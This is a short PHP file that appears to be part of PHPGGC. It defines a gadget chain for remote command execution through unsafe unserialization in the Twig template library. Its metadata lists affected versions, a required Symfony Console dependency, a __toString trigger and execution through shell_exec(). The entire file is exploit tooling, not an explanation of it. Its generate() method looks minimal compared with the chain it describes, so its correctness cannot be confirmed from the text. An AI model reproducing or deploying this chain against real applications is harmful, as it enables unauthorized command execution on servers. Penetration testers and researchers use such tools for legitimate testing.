<?php

namespace GadgetChain\Twig;

class RCE1 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '1.44.8 <= 3.32.1+';
    public static $vector = '__toString';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Needs symfony/console >= 7.3.5 next to twig/twig. No application class is used.
    The command runs through shell_exec() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Twig\Node\Node($parameters['command']);
    }
}
